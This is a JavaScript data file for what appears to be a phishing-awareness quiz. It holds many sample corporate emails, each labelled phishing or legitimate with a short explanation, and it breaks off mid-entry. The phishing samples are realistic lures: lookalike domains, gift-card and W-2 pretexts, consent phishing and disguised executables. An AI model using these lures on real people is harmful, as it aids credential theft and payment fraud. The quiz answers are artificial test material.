const DATA = {
  phish: [
    {
      from: "IT Helpdesk <support@micros0ft-auth-reset.com>",
      subject: "URGENT: Your MFA token expires in 2 hours",
      body: "Your corporate session will be revoked unless you re-verify your authenticator seed immediately at http://aka-ms-verify.net.",
      answer: "Phishing",
      why: "Typosquatted domain ('micros0ft-auth-reset.com'), external link, and artificial 2-hour urgency."
    },
    {
      from: "HR Benefits <benefits@company.com>",
      subject: "Open Enrollment Reminder — Closes Friday at 5 PM",
      body: "Hi team, friendly reminder to review your dental and health elections in Workday via the usual Okta dashboard before Friday.",
      answer: "Legitimate",
      why: "Internal domain, no embedded credential link, and directs users to their normal Okta portal."
    },
    {
      from: "DocuSign Electronic Signature <dse@docusign-viewfiles.org>",
      subject: "Wire Transfer Authorization #88412 Ready for Review",
      body: "You have been sent a confidential financial document. Click 'View Document' and sign in with your Office 365 credentials to unlock.",
      answer: "Phishing",
      why: "Fake DocuSign domain (.org) asking for Office 365 credentials to view a file."
    },
    {
      from: "GitHub <noreply@github.com>",
      subject: "[GitHub] A new SSH key was added to your account",
      body: "The following SSH key was added to your account: SHA256:9xK2m... If you did not add this key, visit https://github.com to remove it.",
      answer: "Legitimate",
      why: "Authentic GitHub security notification domain and official settings URL."
    },
    {
      from: "CEO Sarah Jenkins <s.jenkins.exec@gmail.com>",
      subject: "Quick favor before my flight",
      body: "Are you at your desk? I'm boarding a flight and need you to purchase four $100 Apple gift cards for a client appreciation event. I'll reimburse you tonight.",
      answer: "Phishing",
      why: "Classic CEO gift-card BEC scam sent from a free @gmail.com address."
    },
    {
      from: "Payroll Team <payroll@company.com>",
      subject: "Direct Deposit Change Confirmation",
      body: "Per your request submitted in ADP today, your direct deposit routing has been updated. If you did not make this change, call the internal HR extension x4410 immediately.",
      answer: "Legitimate",
      why: "Legitimate alert from internal payroll with no clickable link, instructing a phone call to an internal extension."
    },
    {
      from: "FedEx Delivery Manager <tracking@fedex-parcel-hold.info>",
      subject: "Delivery Exception: Address Incomplete",
      body: "We could not deliver package #FX99201. Pay a $1.99 redelivery fee and confirm your billing ZIP code at http://fedex-redeliver.info.",
      answer: "Phishing",
      why: "Smishing/phishing lure using a '.info' domain and a small fee to harvest credit card details."
    },
    {
      from: "AWS Billing <no-reply-aws@amazon.com>",
      subject: "AWS Budget Alert: Monthly Spend Exceeded 80%",
      body: "Your AWS account (ID: 4829-1044-9910) has reached 82% of your configured $50.00 monthly budget. Log into the AWS Management Console to inspect Cost Explorer.",
      answer: "Legitimate",
      why: "Standard AWS budget alert from amazon.com without suspicious links or attachment payloads."
    },
    {
      from: "Zoom Meeting Invite <no-reply@zoom.us>",
      subject: "Weekly SOC Sync - Calendar Update",
      body: "Meeting ID: 894 2210 5512. Join via your desktop Zoom client or at https://zoom.us.",
      answer: "Legitimate",
      why: "Valid zoom.us domain and standard meeting ID format."
    },
    {
      from: "Microsoft Quarantine <quarantine@messaging-protect.co>",
      subject: "3 Incoming Messages Blocked — Release Now",
      body: "You have 3 held messages from external senders. Click here to release them to your inbox before automatic deletion.",
      answer: "Phishing",
      why: "Spoofed quarantine notification hosted on an unassociated '.co' domain."
    },
    {
      from: "Accounts Payable <invoices@vendor-billing-support.com>",
      subject: "OVERDUE INVOICE #INV-4092 — FINAL NOTICE",
      body: "Please see attached Invoice_4092.iso and enable macros/run the viewer to approve payment today to avoid late penalties.",
      answer: "Phishing",
      why: "Attached .iso disk image file is a classic malware delivery vector used to bypass Mark-of-the-Web."
    },
    {
      from: "Slack <feedback@slack.com>",
      subject: "New sign-in to your workspace from Chrome on Windows",
      body: "We noticed a new sign-in to your workspace from Charlotte, NC. If this was you, no action is needed.",
      answer: "Legitimate",
      why: "Routine login notification from slack.com with no credential harvesting call-to-action."
    },
    {
      from: "Shared Voicemail <voicemail-service@ringcentral-audio.net>",
      subject: "New Voice Message (0:42) from +1 (704) 555-0198",
      body: "Open the attached Voicemail_0198.html file in your browser to listen to your encrypted audio message.",
      answer: "Phishing",
      why: "HTML attachments masquerading as voicemails are used for HTML smuggling and local credential forms."
    },
    {
      from: "Security Awareness Team <infosec@company.com>",
      subject: "Monthly Patch Window Tonight at 11:00 PM EST",
      body: "Reminder: Workstations will reboot automatically tonight at 11:00 PM EST for routine Windows security updates. Save your work before logging off.",
      answer: "Legitimate",
      why: "Normal internal maintenance notice with no links or requests for credentials."
    },
    {
      from: "Google Drive <drive-shares-noreply@google.com>",
      subject: "Alex Rivera shared 'Q4_Roadmap_Notes' with you",
      body: "Alex Rivera (alex.rivera@company.com) invited you to view 'Q4_Roadmap_Notes' on Google Drive (https://google.com...).",
      answer: "Legitimate",
      why: "Authentic Google Drive share notification pointing to google.com."
    },
    {
      from: "Okta Security <admin@okta-sso-login.com>",
      subject: "Action Required: Push Notification Loop Detected",
      body: "Suspicious MFA push activity was detected. Disable legacy tokens by signing in at https://okta-sso-login.com.",
      answer: "Phishing",
      why: "Lookalike domain 'okta-sso-login.com' designed to steal SSO credentials and intercept MFA."
    },
    {
      from: "LinkedIn <messages-noreply@linkedin.com>",
      subject: "You appeared in 14 searches this week",
      body: "See who's looking at your profile and check out new roles matching your skills on LinkedIn.",
      answer: "Legitimate",
      why: "Standard automated digest from linkedin.com."
    },
    {
      from: "Internal Audit <audit-compliance@company-portal.org>",
      subject: "Mandatory Compliance Survey — 100% Completion Required",
      body: "All employees must download Compliance_Form.zip (Password: 2026) and submit the enclosed executable by EOD.",
      answer: "Phishing",
      why: "Password-protected ZIP file containing an executable is used to evade email antivirus scanning."
    },
    {
      from: "Stripe <support@stripe.com>",
      subject: "Your payout of $1,240.00 is on the way",
      body: "A payout of $1,240.00 has been initiated to your bank account ending in 4821. View details in your Stripe Dashboard.",
      answer: "Legitimate",
      why: "Genuine transactional notification from stripe.com with no suspicious links."
    },
    {
      from: "Zoom Support <billing@zoom-renewals.com>",
      subject: "Your Pro License Failed to Renew",
      body: "Your company Zoom room will be suspended in 1 hour. Update your corporate card at http://zoom-renewals.com.",
      answer: "Phishing",
      why: "Fake billing domain ('zoom-renewals.com') paired with a 1-hour account suspension threat."
    },
    {
      from: "Cloudflare <noreply@cloudflare.com>",
      subject: "SSL Certificate Renewed for yourdomain.com",
      body: "Your Universal SSL certificate for yourdomain.com has been automatically renewed. No action is required.",
      answer: "Legitimate",
      why: "Informational notice from Cloudflare's official notification subdomain with zero action required."
    },
    {
      from: "HR Recruiting <talent@company-careers.net>",
      subject: "Updated Employee Handbook — Sign & Return",
      body: "Please log in with your Windows domain username and password at http://198.51.100 to acknowledge the new remote work policy.",
      answer: "Phishing",
      why: "Raw IP address URL asking for Windows domain credentials."
    }
      ,{
      from: "Microsoft Entra ID <consent-alerts@entra-app-verify.com>",
      subject: "Approve Third-Party App: 'PDF_Converter_Pro' Permissions",
      body: "An application requested Mail.Read and Files.ReadWrite.All permissions on your account. Click here to grant consent.",
      answer: "Phishing",
      why: "Illicit OAuth consent phishing attempting to gain persistent API access to your mailbox and files without needing your password."
    },
    {
      from: "Atlassian Jira <jira@company.atlassian.net>",
      subject: "[JIRA-4819] Assigned to you: Update firewall egress rule for staging",
      body: "Marcus Vance assigned JIRA-4819 to you. Priority: Medium. View issue in your Jira workspace.",
      answer: "Legitimate",
      why: "Standard Jira ticket assignment notification from the official atlassian.net subdomain."
    },
    {
      from: "IRS Tax Compliance <notice@irs-refund-disbursement.org>",
      subject: "Action Required: Corporate W-2 & EIN Verification Form",
      body: "Due to 2026 tax code updates, payroll administrators must upload all employee W-2 PDFs to our secure portal by 5:00 PM today.",
      answer: "Phishing",
      why: "Classic W-2 harvesting BEC scam using a fake '.org' domain; the IRS never requests bulk W-2 uploads via email."
    },
    {
      from: "Apple Business Manager <noreply@apple.com>",
      subject: "Your organization's APNs certificate expires in 30 days",
      body: "The Apple Push Notification service certificate for your MDM server will expire soon. Sign in to apple.com to renew.",
      answer: "Legitimate",
      why: "Authentic Apple Business Manager lifecycle notice referencing the official apple.com portal."
    },
    {
      from: "MFA Migration Team <security@company-mfa-enroll.net>",
      subject: "Scan QR Code to Transfer Authenticator Tokens",
      body: "We are upgrading our MFA provider. Open your phone camera and scan the attached QR code image to migrate your account before lockout.",
      answer: "Phishing",
      why: "Quishing (QR code phishing) moves the attack to a personal mobile device that lacks corporate browser/EDR protections."
    },
    {
      from: "PagerDuty <no-reply@pagerduty.com>",
      subject: "[TRIGGERED] Incident #9021: High CPU on prod-db-replica-02",
      body: "Service: Production PostgreSQL. Assigned to: On-Call Infra. Acknowledge via the PagerDuty mobile app or web console.",
      answer: "Legitimate",
      why: "Routine automated infrastructure alert from pagerduty.com with no credential links."
    },
    {
      from: "Vendor ACH Desk <accounting@apex-logistics-inc.com>",
      subject: "Updated Remittance Banking Instructions — Effective Immediately",
      body: "Please note our Chase bank account changed yesterday. Route all future wire payments to our new routing number listed in the attached PDF.",
      answer: "Phishing",
      why: "Unverified vendor bank-account change request—a classic payment diversion scam unless confirmed via a known phone number."
    },
    {
      from: "1Password Business <support@1password.com>",
      subject: "Your vault export was completed",
      body: "A vault export was triggered from your Windows desktop client at 2:14 PM EST. If you did not initiate this, contact your team administrator.",
      answer: "Legitimate",
      why: "Genuine audit notification from 1password.com alerting the user to a sensitive vault action."
    },
    {
      from: "GoDaddy Domain Services <renewals@godaddy-dns-billing.com>",
      subject: "CRITICAL: Domain Suspension Notice for company.com",
      body: "Auto-renewal failed for company.com. Your website and MX records will go offline in 4 hours unless you pay $89.99 at godaddy-dns-billing.com.",
      answer: "Phishing",
      why: "Domain slamming/scareware sent from a lookalike domain ('godaddy-dns-billing.com') threatening immediate DNS takedown."
    },
    {
      from: "Salesforce <noreply@salesforce.com>",
      subject: "Sandbox Refresh Completed: UAT_Env_2026",
      body: "Your Salesforce Sandbox 'UAT_Env_2026' has finished refreshing and is ready for testing via salesforce.com.",
      answer: "Legitimate",
      why: "Legitimate automated platform notification pointing to the official salesforce.com domain."
    },
    {
      from: "Microsoft Teams <no-reply@teams-missed-chat.com>",
      subject: "You have 4 unread direct messages from HR Director",
      body: "Someone tried to reach you on Microsoft Teams while you were away. Click 'Reply in Teams' and enter your work login to view the chat.",
      answer: "Phishing",
      why: "Fake Teams missed-message notification hosted on an external domain ('teams-missed-chat.com')."
    },
    {
      from: "CrowdStrike Falcon <noreply@crowdstrike.com>",
      subject: "Weekly Sensor Health Summary — 99.4% Online",
      body: "Your weekly Falcon console summary is ready. 3 endpoints have been offline for more than 14 days. Log in to your Falcon console to review.",
      answer: "Legitimate",
      why: "Standard EDR administrative digest from crowdstrike.com without embedded login URLs."
    },
    {
      from: "Calendly <notifications@calendly-booking-confirm.info>",
      subject: "Invitation: Compensation Adjustment Review @ Thu 3:00 PM",
      body: "Download and open the attached Meeting_Agenda.ics.exe file to confirm your attendance and view salary band details.",
      answer: "Phishing",
      why: "Double-extension executable ('.ics.exe') disguised as a calendar invite."
    },
    {
      from: "Adobe Creative Cloud <message@adobe.com>",
      subject: "You've been granted access to Adobe Acrobat Pro",
      body: "Your IT administrator assigned you an Adobe Acrobat Pro license. Open the Creative Cloud desktop app to start using it.",
      answer: "Legitimate",
      why: "Valid license provisioning email from adobe.com directing the user to the local desktop app."
    },
    {
      from: "Cisco AnyConnect <vpn-update@cisco-client-patch.org>",
      subject: "Mandatory VPN Client Zero-Day Patch Required",
      body: "Remote access will be blocked tonight unless you install AnyConnect_Hotfix_v5.msi from the link below.",
      answer: "Phishing",
      why: "Malicious MSI installer hosted on an unofficial domain ('cisco-client-patch.org')."
    },
    {
      from: "Concur Expense <AutoNotification@concursolutions.com>",
      subject: "Expense Report #EXP-7712 Approved ($342.18)",
      body: "Your travel expense report 'Charlotte Client Visit' has been approved by your manager and queued for reimbursement.",
      answer: "Legitimate",
      why: "Authentic SAP Concur notification from concursolutions.com with no credential prompts."
    },
    {
      from: "Dropbox Transfer <no-reply@dropbox-fileshare-secure.net>",
      subject: "Layoff_List_2026_Final.xlsx shared with you",
      body: "An anonymous colleague shared a confidential spreadsheet with you. Sign in with your corporate email to preview the file.",
      answer: "Phishing",
      why: "Emotional curiosity lure ('Layoff_List') paired with a spoofed Dropbox domain to harvest SSO credentials."
    },
    {
      from: "GitLab <gitlab@company.com>",
      subject: "Pipeline #10492 failed on branch main",
      body: "Commit a81f92c by j.doe failed stage 'unit-tests'. View build logs on your internal GitLab instance.",
      answer: "Legitimate",
      why: "Internal CI/CD build failure notice from the company's own GitLab subdomain."
    },
    {
      from: "Helpdesk Ticket #9921 <support@zendesk-it-portal.com>",
      subject: "Your laptop replacement request requires supervisor sign-off",
      body: "Reply to this email with your current Windows login password so our technician can migrate your local profile before shipping.",
      answer: "Phishing",
      why: "Legitimate IT support will never ask you to email your plaintext password."
    },
    {
      from: "Workday <company@myworkday.com>",
      subject: "New Training Assigned: Annual Data Privacy & GDPR",
      body: "You have a new compliance course due in 14 days. Access Workday through your normal company SSO bookmark to complete it.",
      answer: "Legitimate",
      why: "Authentic Workday notification from myworkday.com advising the user to use their existing SSO bookmark."
    },
    {
      from: "SendGrid Support <compliance@sendgrid-account-hold.com>",
      subject: "API Key Compromised — Rotate Immediately",
      body: "We detected spam originating from your transactional mail server. Click here to validate your root API key and prevent suspension.",
      answer: "Phishing",
      why: "Credential-harvesting lure targeting developer API keys on a lookalike domain."
    },
    {
      from: "Let's Encrypt Expiry Bot <expiry@letsencrypt.org>",
      subject: "Let's Encrypt certificate expiration notice for 'company.com'",
      body: "Your certificate is due to expire in 19 days. Please ensure your ACME client (Certbot) is configured to auto-renew.",
      answer: "Legitimate",
      why: "Standard automated reminder from letsencrypt.org with no links asking for logins."
    },
    {
      from: "UPS Freight <tracking@ups-customs-clearance.co>",
      subject: "Customs Hold: Commercial Sample Shipment #1Z99281",
      body: "Your package is held at customs. Download the attached Commercial_Invoice.xlsm and click 'Enable Content' to release.",
      answer: "Phishing",
      why: "Macro-enabled Excel file ('.xlsm') instructing the user to click 'Enable Content' to run malicious VBA macros."
    },
    {
      from: "ZoomInfo <noreply@zoominfo.com>",
      subject: "Monthly Data Privacy Notice",
      body: "This is a routine transparency notice regarding your business contact profile in our directory. No action is needed.",
      answer: "Legitimate",
      why: "Standard privacy compliance email from zoominfo.com."
    },
    {
      from: "Bitwarden Enterprise <admin@bitwarden-vault-sync.com>",
      subject: "Master Password Verification Required After Server Upgrade",
      body: "To re-encrypt your enterprise vault keys following our zero-knowledge cluster upgrade, enter your Master Password here.",
      answer: "Phishing",
      why: "Zero-knowledge password managers never ask you to enter your Master Password via an email link."
    },
    {
      from: "ServiceNow <company@service-now.com>",
      subject: "Incident INC0049102 has been resolved",
      body: "Your ticket regarding 'Monitor flickering on docking station' has been marked Resolved. If the issue persists, reopen via the IT portal.",
      answer: "Legitimate",
      why: "Genuine ServiceNow ticket resolution email from service-now.com."
    },
    {
      from: "Apple Support <appleid@id-apple-locked.com>",
      subject: "Your corporate iPhone was located in Moscow, RU",
      body: "Find My iPhone detected a sign-in attempt abroad. Click 'Lock Device Now' and enter your Apple ID and device passcode to wipe it.",
      answer: "Phishing",
      why: "Scareware lure asking for both your Apple ID password and device unlock passcode on a fake domain."
    },
    {
      from: "Duo Security <no-reply@duosecurity.com>",
      subject: "New device enrolled: iPhone 18 Pro",
      body: "A new mobile device was enrolled in Duo Two-Factor Authentication for your account. If you did not authorize this, contact IT Security immediately.",
      answer: "Legitimate",
      why: "Authentic security enrollment alert from duosecurity.com with zero phishing links."
    },
    {
      from: "PayPal Billing <service@paypal-merchant-receipt.net>",
      subject: "Receipt for your payment of $899.00 to GeekSquad Support",
      body: "You sent an automatic payment of $899.00. Didn't authorize this charge? Call our 24/7 refund cancellation desk at +1 (888) 555-0143 immediately.",
      answer: "Phishing",
      why: "Callback phishing (TOAD): fake high-dollar invoice designed to make you call a scam call center."
    },
    {
      from: "Datadog Alerts <noreply@datadoghq.com>",
      subject: "[Recovered] Monitor: API Gateway 5xx Error Rate < 1%",
      body: "The alert 'API Gateway 5xx Error Rate' has recovered. View metric history in your Datadog dashboard.",
      answer: "Legitimate",
      why: "Routine automated monitoring recovery notice from datadoghq.com."
    },
    {
      from: "Google Workspace Admin <admin-alerts@google-workspace-quota.com>",
      subject: "Gmail Storage 99.8% Full — Incoming Emails Bouncing",
      body: "Your mailbox has exceeded its 30GB limit. Click 'Claim Free 100GB Upgrade' to prevent incoming mail loss.",
      answer: "Phishing",
      why: "Fake storage quota panic lure on an unofficial domain ('google-workspace-quota.com')."
    },
    {
      from: "Notion <notify@mail.notion.so>",
      subject: "Jordan Lee mentioned you in 'Incident Response Runbook'",
      body: "Jordan Lee left a comment tagging you on the Containment Checklist page. Open Notion to view the thread.",
      answer: "Legitimate",
      why: "Authentic collaboration notification from Notion's official mail subdomain."
    },
    {
      from: "LinkedIn Recruiter <inmail@linkedin-talent-connect.com>",
      subject: "Confidential Principal Security Architect Role ($280k Remote)",
      body: "Our client is impressed by your background. Download the attached Job_Spec_Confidential.scr to review the compensation package.",
      answer: "Phishing",
      why: "'.scr' (Windows screensaver) is an executable file format frequently used in spear-phishing against tech professionals."
    },
    {
      from: "Okta <noreply@okta.com>",
      subject: "Password changed for your Okta account",
      body: "Your Okta password was successfully changed on Dec 20, 2026. If you did not make this change, contact your helpdesk right away.",
      answer: "Legitimate",
      why: "Genuine security confirmation email from okta.com."
    },
    {
      from: "Adobe Sign <echosign@adobesign-documents.org>",
      subject: "Severance & NDA Agreement — Signature Required Within 2 Hours",
      body: "HR has uploaded a confidential agreement requiring your electronic signature. Log in via Google or Microsoft SSO to read.",
      answer: "Phishing",
      why: "High-stress pretext ('Severance Agreement') paired with a fake domain ('adobesign-documents.org')."
    },
    {
      from: "GitHub Dependabot <notifications@github.com>",
      subject: "[company/web-portal] High severity vulnerability in express-fileupload",
      body: "Dependabot alert #42: Prototype pollution vulnerability detected in package-lock.json. View pull request on GitHub.",
      answer: "Legitimate",
      why: "Standard automated dependency security alert from github.com."
    },
    {
      from: "SonicWall Security <support@sonicwall-firmware-alert.com>",
      subject: "Emergency SSL-VPN Security Hotfix Available",
      body: "Download the attached firmware image and upload it to your firewall appliance immediately to block active ransomware exploits.",
      answer: "Phishing",
      why: "Rogue firmware update lure delivered via email attachment from an unofficial domain."
    },
    {
      from: "Trello <do-not-reply@trello.com>",
      subject: "Card moved: 'Q1 Penetration Test Scope' moved to In Review",
      body: "Samira Patel moved 'Q1 Penetration Test Scope' from Doing to In Review on board Security Operations.",
      answer: "Legitimate",
      why: "Routine project management notification from trello.com."
    },
    {
      from: "Microsoft OneDrive <share@onedrive-secure-docs.com>",
      subject: "2026_Employee_Bonus_Schedule.pdf",
      body: "Finance shared a protected PDF with you. Enable browser popups and sign in to view the encrypted OneDrive file.",
      answer: "Phishing",
      why: "Classic bonus-schedule bait hosted on a spoofed domain ('onedrive-secure-docs.com')."
    },
    {
      from: "HubSpot <noreply@hubspot.com>",
      subject: "Two-factor authentication backup codes generated",
      body: "New 2FA backup codes were generated for your HubSpot account. Store them in a secure password manager.",
      answer: "Legitimate",
      why: "Genuine account security notice from hubspot.com."
    },
    {
      from: "QuickBooks Online <invoice@intuit-quickbooks-pay.com>",
      subject: "Past Due Balance: $4,120.00 — Legal Action Pending",
      body: "Click 'View & Pay Invoice' to settle your overdue SaaS subscription before collections proceedings begin.",
      answer: "Phishing",
      why: "Fake Intuit/QuickBooks domain using legal threats to force hasty clicks."
    },
    {
      from: "Docker Hub <no-reply@docker.com>",
      subject: "New access token created on your Docker account",
      body: "A Personal Access Token named 'ci-deploy-bot' with Read-Only scope was created. Manage tokens at docker.com.",
      answer: "Legitimate",
      why: "Authentic security notification from docker.com."
    },
    {
      from: "Internal IT Helpdesk <helpdesk@company.com>",
      subject: "Reminder: Reboot required to finish CrowdStrike sensor update",
      body: "Hi everyone, please restart your laptop at your convenience before Friday so the latest endpoint agent update completes. No links or action needed.",
      answer: "Legitimate",
      why: "Normal internal IT communication from the company's actual domain with no external links."
    },
    {
      from: "WeTransfer <noreply@wetransfer-downloads.net>",
      subject: "CAD_Blueprints_Rev4.zip (184 MB) sent to you",
      body: "Your files will expire in 24 hours. Click 'Download Files' and authenticate with your corporate email to verify recipient identity.",
      answer: "Phishing",
      why: "Spoofed WeTransfer domain ('wetransfer-downloads.net') asking for corporate email credentials to download a file."
    },
    {
      from: "Cloudflare <billing@cloudflare.com>",
      subject: "Invoice #CF-882910 Available",
      body: "Your monthly Cloudflare Pro invoice ($20.00) has been paid automatically. Download your PDF receipt inside the Cloudflare Dashboard.",
      answer: "Legitimate",
      why: "Genuine billing confirmation from cloudflare.com with no attached executables or external login links."
    },
    {
      from: "Box Cloud Storage <no-reply@box-enterprise-sync.com>",
      subject: "Security Alert: Unusual File Download Volume Detected",
      body: "412 files were downloaded from your Box folder in 3 minutes. Click here to review the activity log and block the session.",
      answer: "Phishing",
      why: "Fake security alert lure hosted on 'box-enterprise-sync.com' to trick users into entering SSO credentials."
    },
    {
      from: "Linear <notifications@linear.app>",
      subject: "SEC-114: Rotate staging database credentials",
      body: "Devon Brooks commented: 'Done—updated Secrets Manager and verified app connectivity.'",
      answer: "Legitimate",
      why: "Standard issue tracker update from linear.app."
    },
    {
      from: "Microsoft Exchange <postmaster@exchange-quarantine-admin.com>",
      subject: "Undeliverable Mail: Bounce Queue Full",
      body: "4 outbound emails failed to deliver due to SPF validation errors. Click 'Fix Mail Routing' and sign in as Global Admin.",
      answer: "Phishing",
      why: "Spear-phishing aimed specifically at IT admins using a fake Exchange admin domain."
    },
    {
      from: "Figma <no-reply@figma.com>",
      subject: "Maya Lin invited you to edit 'Security Dashboard Wireframes'",
      body: "Open in Figma to view and comment on the updated UI mockups.",
      answer: "Legitimate",
      why: "Authentic collaboration invite from figma.com."
    },
    {
      from: "LastPass Security <security@lastpass-vault-alert.org>",
      subject: "Unauthorized Login Blocked from IP 103.44.19.8",
      body: "Someone attempted to unlock your vault using your Master Password. Click 'Secure My Vault' to rotate your encryption key.",
      answer: "Phishing",
      why: "Spoofed '.org' domain preying on breach anxiety to harvest vault credentials."
    },
    {
      from: "Twilio <notices@twilio.com>",
      subject: "API Usage Threshold Reached (75% of Daily Limit)",
      body: "Your Twilio project 'SMS-2FA-Prod' has reached 75% of its configured daily message threshold. Adjust limits in the Twilio Console.",
      answer: "Legitimate",
      why: "Standard operational usage alert from twilio.com."
    },
    {
      from: "HR Payroll <payroll@company-directdeposit.com>",
      subject: "Action Needed: Confirm Routing Number Before Friday Pay Run",
      body: "Due to a bank merger, employees using Bank of America must re-verify their account and routing numbers at the link below.",
      answer: "Phishing",
      why: "Lookalike domain ('company-directdeposit.com') attempting to steal banking details."
    },
    {
      from: "Sentry <noreply@getsentry.com>",
      subject: "[prod-api] New Issue: TypeError: Cannot read properties of undefined",
      body: "Error occurred 18 times in the last 10 minutes on release v2.4.1. Inspect stack trace in Sentry.",
      answer: "Legitimate",
      why: "Routine application error alert from Sentry's official notification domain."
    },
    {
      from: "Cisco Webex <messenger@webex-meeting-rec.com>",
      subject: "Recording Available: All-Hands Q4 Town Hall",
      body: "Watch the recorded meeting and download the transcript at webex-meeting-rec.com using your SSO login.",
      answer: "Phishing",
      why: "Fake Webex recording site ('webex-meeting-rec.com') harvesting enterprise SSO logins."
    },
    {
      from: "Apple App Store Connect <no_reply@apple.com>",
      subject: "Your TestFlight build 1.4.2 (88) is ready to test",
      body: "Internal testers can now install build 1.4.2 via the TestFlight iOS app.",
      answer: "Legitimate",
      why: "Genuine developer build notification from Apple."
    },
    {
      from: "DigiCert Support <validation@digicert-ssl-renew.net>",
      subject: "Wildcard TLS Certificate Revocation Warning",
      body: "Your *.company.com certificate failed domain control validation. Upload your private key (.key) here to prevent immediate revocation.",
      answer: "Phishing",
      why: "A legitimate Certificate Authority will NEVER ask you to upload or send your private key."
    },
    {
      from: "Asana <no-reply@asana.com>",
      subject: "Daily Task Summary: 2 tasks due today",
      body: "You have 2 tasks due today in 'SOC Onboarding Checklist'. Open Asana to update your progress.",
      answer: "Legitimate",
      why: "Standard daily task digest from asana.com."
    },
    {
      from: "Meta Business <security@facebook-business-appeal.com>",
      subject: "Ad Account Restricted for Policy Violation",
      body: "Your corporate ad account will be permanently deleted in 12 hours. Submit your ID and login credentials to appeal.",
      answer: "Phishing",
      why: "Classic social media ad-account suspension scam hosted on a fake domain."
    },
    {
      from: "Vercel <ship@vercel.com>",
      subject: "Deployment ready for preview: sec-drill-v2-git-main.vercel.app",
      body: "Your latest Git commit built cleanly in 14 seconds. Preview the deployment in your Vercel dashboard.",
      answer: "Legitimate",
      why: "Genuine build deployment notification from vercel.com."
    },
    {
      from: "Microsoft Defender <alerts@defender-endpoint-scan.com>",
      subject: "Trojan:Win32/Emotet Detected on Your PC",
      body: "Windows Defender found critical malware that requires manual removal. Download Defender_Cleaner_Tool.exe immediately.",
      answer: "Phishing",
      why: "Scareware tricking users into downloading a malicious '.exe' disguised as an antivirus cleaner."
    },
    {
      from: "Zoom <no-reply@zoom.us>",
      subject: "Cloud Recording for 'Vendor Security Review' is ready",
      body: "Your cloud recording is now available in your Zoom web portal under Recordings.",
      answer: "Legitimate",
      why: "Authentic Zoom cloud recording notice from zoom.us."
    },
    {
      from: "Internal Facilities <facilities@company.com>",
      subject: "Badge Reader Maintenance on 3rd Floor Tomorrow (8 AM - 9 AM)",
      body: "Security personnel will be stationed at the 3rd-floor stairwell door tomorrow morning while the badge reader firmware is updated.",
      answer: "Legitimate",
      why: "Normal internal facilities notice from the company domain with no links or requests."
    },
    {
      from: "DHL Express <delivery@dhl-waybill-track.org>",
      subject: "Signature Required for International Document #8829104",
      body: "Open the attached Waybill_8829104.img file to print your customs release barcode.",
      answer: "Phishing",
      why: "Attached '.img' disk image file used to mount and execute malware payloads."
    },
    {
      from: "MongoDB Atlas <mongodb-atlas@mongodb.com>",
      subject: "Automated Backup Snapshot Completed for Cluster0",
      body: "Your scheduled daily snapshot completed successfully. View backup retention settings in MongoDB Atlas.",
      answer: "Legitimate",
      why: "Standard database backup confirmation from mongodb.com."
    },
    {
      from: "Grammarly Business <info@grammarly-team-license.com>",
      subject: "Your Corporate Seat Was Revoked by Admin",
      body: "Click 'Reclaim License' within 24 hours to keep your personal dictionary and writing history.",
      answer: "Phishing",
      why: "Fake SaaS license revocation lure on an external domain ('grammarly-team-license.com')."
    },
    {
      from: "Stripe <receipts@stripe.com>",
      subject: "Receipt from GitHub, Inc. (#2941-8810)",
      body: "Payment of $4.00 for GitHub Pro was processed successfully. No action required.",
      answer: "Legitimate",
      why: "Authentic transactional receipt from stripe.com."
    },
    {
      from: "Apple iCloud <noreply@icloud-storage-billing.co>",
      subject: "Photos & Notes Will Be Deleted Today",
      body: "Your iCloud+ payment method declined. Update your card details at icloud-storage-billing.co to avoid permanent data loss.",
      answer: "Phishing",
      why: "Fake '.co' billing domain preying on fear of losing personal photos."
    },
    {
      from: "Okta Verify <noreply@okta.com>",
      subject: "New browser sign-in from Firefox on Linux",
      body: "Your Okta account was used to sign in from a new browser. If this was you, you can safely ignore this message.",
      answer: "Legitimate",
      why: "Routine security sign-in alert from okta.com."
    },
    {
      from: "HR Compensation <bonuses@company-hr-portal.net>",
      subject: "Q4 Spot Bonus Nomination — Accept Award",
      body: "Your manager nominated you for a $500 spot bonus! Log in with your corporate credentials at company-hr-portal.net to claim.",
      answer: "Phishing",
      why: "Financial reward bait hosted on a lookalike domain ('company-hr-portal.net')."
    },
    {
      from: "Netlify <team@netlify.com>",
      subject: "Build succeeded for site 'cyber-arcade'",
      body: "Site deploy is live! View deploy summary and Lighthouse scores in your Netlify dashboard.",
      answer: "Legitimate",
      why: "Authentic static-site build notification from netlify.com."
    },
    {
      from: "Microsoft 365 <no-reply@m365-tenant-audit.com>",
      subject: "Global Administrator Role Assignment Notice",
      body: "You have been added to the Global Administrator group. If this is an error, click here to decline the role.",
      answer: "Phishing",
      why: "Reverse-psychology lure ('click to decline admin privileges') on a fake M365 domain."
    },
    {
      from: "Calendly <notifications@calendly.com>",
      subject: "Confirmed: 1:1 Check-in with Manager on Tuesday at 10:00 AM",
      body: "Event added to your calendar. Need to make changes? Reschedule or cancel via Calendly.",
      answer: "Legitimate",
      why: "Standard calendar confirmation from calendly.com."
    },
    {
      from: "Cisco Meraki <alerts@meraki-cloud-status.com>",
      subject: "Switch Port Flap Detected on Core-SW-01",
      body: "Download the attached diagnostic packet capture (capture.bat) and run it on your workstation to test uplink latency.",
      answer: "Phishing",
      why: "Executable Windows batch file ('.bat') disguised as a network packet capture."
    },
    {
      from: "GitHub <noreply@github.com>",
      subject: "[GitHub] Third-party OAuth application authorized",
      body: "You recently authorized 'Visual Studio Code' to access your GitHub account. Visit github.com to review.",
      answer: "Legitimate",
      why: "Genuine OAuth authorization confirmation from github.com."
    },
    {
      from: "DocuSign <dse@docusign-hr-onboarding.com>",
      subject: "Updated Non-Compete Addendum — Action Required",
      body: "All staff must review and sign the updated addendum. Enter your email password to decrypt the PDF envelope.",
      answer: "Phishing",
      why: "Fake DocuSign domain asking for an email password to 'decrypt' a document."
    },
    {
      from: "AWS Health <no-reply-aws@amazon.com>",
      subject: "Scheduled EC2 Maintenance Notification [us-east-1]",
      body: "One of your EC2 instances (i-09a8b7c6d5e4f3a21) is scheduled for underlying host maintenance on Jan 12, 2027.",
      answer: "Legitimate",
      why: "Routine AWS infrastructure maintenance notice from amazon.com."
    },
    {
      from: "Helpdesk Password Bot <pwd-expiry@company-helpdesk.org>",
      subject: "Active Directory Password Expires in 1 Day",
      body: "Your Windows domain password expires tomorrow. Click 'Keep Current Password' to bypass the 90-day reset policy.",
      answer: "Phishing",
      why: "Impossible promise ('click to keep your current password') on a spoofed '.org' domain."
    },
    {
      from: "Internal Security Ops <soc@company.com>",
      subject: "Scheduled Phishing Simulation Complete — Great Job!",
